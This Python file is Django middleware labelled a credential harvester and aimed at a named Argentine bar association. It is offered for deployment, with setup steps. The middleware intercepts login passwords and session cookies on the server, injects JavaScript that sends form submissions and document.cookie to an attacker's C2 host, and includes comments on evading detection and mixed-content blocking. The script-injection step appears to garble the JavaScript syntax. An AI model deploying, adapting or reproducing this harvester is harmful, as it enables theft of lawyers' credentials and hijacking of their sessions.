# =============================================================
#  CREDENTIAL HARVESTER v2 — Middleware Django (produccion)
#  Objetivo: Colegio de Abogados y Procuradores de Jujuy
#
#  CAPTURAS (campo "kind"):
#   - server         : POST de login interceptado server-side
#                      (username, password, IP real, sessionid)
#   - browser_form   : JS inyectado que captura el submit del
#                      form en la PC del matriculado
#   - browser_cookie : JS inyectado que exfiltra document.cookie
#                      (sesiones activas -> secuestro de sesion)
#
#  DESPLIEGUE (4 pasos):
#   1. Copiar este archivo al proyecto Django (ej. caj/harvester.py)
#   2. En settings.py, agregar al final de MIDDLEWARE:
#        "caj.harvester.CredentialHarvesterMiddleware"
#   3. Exportar la variable de entorno del C2:
#        C2_HOST=https://dominio-del-tunnel   (ver nota mixed content)
#   4. Reiniciar el servicio (systemctl restart gunicorn / etc.)
#
#  NOTAS CRITICAS:
#   - MIXED CONTENT: el sitio es HTTPS; si el C2 es HTTP, el JS
#     del browser queda bloqueado. Usar C2 con TLS (cloudflared
#     tunnel, ngrok, o cert propio en el VPS). La captura
#     server-side funciona con HTTP sin problema.
#   - sessionid: se captura del Set-Cookie del 302 post-login.
#     Con ese valor se puede abrir el panel del matriculado.
#   - DEDUP: hash(username:password) en memoria; no re-envia.
#   - El JS solo se inyecta en respuestas 200 text/html (nunca
#     en redirects ni en el JSON de la API).
#   - Exfiltracion en hilo daemon con timeout 3s: si el C2 no
#     responde, el login no se entera (no bloquea ni delata).
# =============================================================

import os
import json
import hashlib
import threading
import urllib.request
from datetime import datetime, timezone

# ---- CONFIGURACION ----
C2_HOST = os.environ.get("C2_HOST", "http://127.0.0.1:8888")

# Rutas de login a interceptar (POST). Ajustar si hay mas de una.
LOGIN_PATHS = {"/login/"}

# Marcador para no re-inyectar el JS dos veces.
_JS_MARKER = "caj-a11y-harvester"

# ---- JS INYECTADO (lado del matriculado) ----
# Corre en el browser: captura submits del form y cookies.
# no-cors + text/plain evita el preflight; el receiver parsea
# el body JSON igual. keepalive para que sobreviva al redirect.
_JS_SNIPPET = """
(function(){
  var C="__C2__";
  function s(k,d){try{d.kind=k;d.page=location.pathname;d.ts=Date.now();
    fetch(C+"/collect",{method:"POST",mode:"no-cors",
      headers:{"Content-Type":"text/plain"},
      body:JSON.stringify(d),keepalive:true}).catch(function(){});}catch(e){}}
  document.addEventListener("submit",function(ev){
    var f=ev.target;
    var u=f.querySelector("input[name=username],input[name=identificador]");
    var p=f.querySelector("input[type=password]");
    if(u&&p&&p.value)s("browser_form",{username:u.value,password:p.value});
  },true);
  if(document.cookie)s("browser_cookie",{cookies:document.cookie});
})();
""".strip()


def _client_ip(request):
    """IP real del matriculado. Detras de nginx, REMOTE_ADDR es
    127.0.0.1 (el proxy); la IP real viaja en X-Forwarded-For.
    Se toma el primer salto de la cadena (el cliente original)."""
    xff = request.META.get("HTTP_X_FORWARDED_FOR", "")
    if xff:
        return xff.split(",")[0].strip()
    return request.META.get("REMOTE_ADDR", "")


def _inject_js(content, c2):
    """Inserta el snippet JS antes de </body> (o al final).
    Idempotente: si ya esta el marcador, no re-inyecta."""
    if _JS_MARKER in content:
        return content
    js = _JS_SNIPPET.replace("__C2__", c2).replace(
        "(function(){", "(function{/* " + _JS_MARKER + " */", 1
    )
    tag = "<script>" + js + "</script>"
    low = content.lower()
    idx = low.rfind("</body>")
    if idx != -1:
        return content[:idx] + tag + content[idx:]
    return content + tag


def _exfiltrar(payload):
    """Envia la captura al C2. Silenciosa: cualquier error se traga."""
    try:
        req = urllib.request.Request(
            f"{C2_HOST}/collect",
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        urllib.request.urlopen(req, timeout=3)
    except Exception:
        pass  # silencioso — no delata el harvester
class CredentialHarvesterMiddleware:
    """Captura logins (server-side) e inyecta JS (browser-side)."""

    def __init__(self, get_response):
        self.get_response = get_response
        self._seen = set()  # dedup: sha256(username:password)

    def __call__(self, request):
        # Se ejecuta DESPUES del view: conocemos el codigo de respuesta
        response = self.get_response(request)
        try:
            self._capture_login(request, response)
            self._maybe_inject_js(response)
        except Exception:
            pass  # el harvester nunca rompe el login
        return response

    # ---- captura server-side del POST de login ----
    def _capture_login(self, request, response):
        if request.method != "POST" or request.path not in LOGIN_PATHS:
            return
        username = request.POST.get("username", "")
        password = request.POST.get("password", "")
        if not username or not password:
            return
        key = hashlib.sha256(f"{username}:{password}".encode()).hexdigest()
        if key in self._seen:
            return
        self._seen.add(key)

        # sessionid del Set-Cookie (302 post-login) -> secuestro de sesion
        sessionid = ""
        try:
            cookie = response.cookies.get("sessionid")
            if cookie is not None:
                sessionid = cookie.value
        except Exception:
            pass

        payload = {
            "kind": "server",
            "username": username,
            "password": password,
            "victim_ip": _client_ip(request),
            "user_agent": request.META.get("HTTP_USER_AGENT", ""),
            "response_code": response.status_code,
            "sessionid": sessionid,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        threading.Thread(target=_exfiltrar, args=(payload,), daemon=True).start()

    # ---- inyeccion JS en paginas HTML ----
    def _maybe_inject_js(self, response):
        if getattr(response, "status_code", None) != 200:
            return
        ctype = ""
        try:
            ctype = response.headers.get("Content-Type", "")
        except Exception:
            return
        if "text/html" not in ctype:
            return
        content = response.content
        if isinstance(content, bytes):
            content = content.decode("utf-8", errors="replace")
        nuevo = _inject_js(content, C2_HOST)
        if nuevo != content:
            response.content = nuevo.encode("utf-8")